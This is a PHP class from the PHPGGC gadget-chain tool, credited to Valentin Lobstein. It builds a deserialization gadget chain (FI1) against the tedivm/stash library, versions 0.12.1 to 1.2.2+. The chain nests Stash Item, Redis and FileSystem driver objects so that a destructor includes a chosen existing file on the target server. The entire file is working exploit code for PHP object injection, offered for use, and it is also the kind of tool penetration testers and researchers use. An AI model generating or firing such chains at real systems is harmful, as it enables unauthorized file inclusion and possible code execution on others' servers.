<?php

namespace GadgetChain\Stash;

class FI1 extends \PHPGGC\GadgetChain\FileInclude
{
    public static $version = '0.12.1 <= 1.2.2+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'tedivm/stash. The path must pass file_exists(), so php://filter does not
    work here: include a file that already exists on the target.';

    public function generate(array $parameters)
    {
        return new \Stash\Item(
            ['x', 'x'],
            new \Stash\Driver\Redis(
                new \Stash\Item(
                    new \stdClass(),
                    new \Stash\Driver\FileSystem($parameters['remote_path'])
                )
            )
        );
    }
}
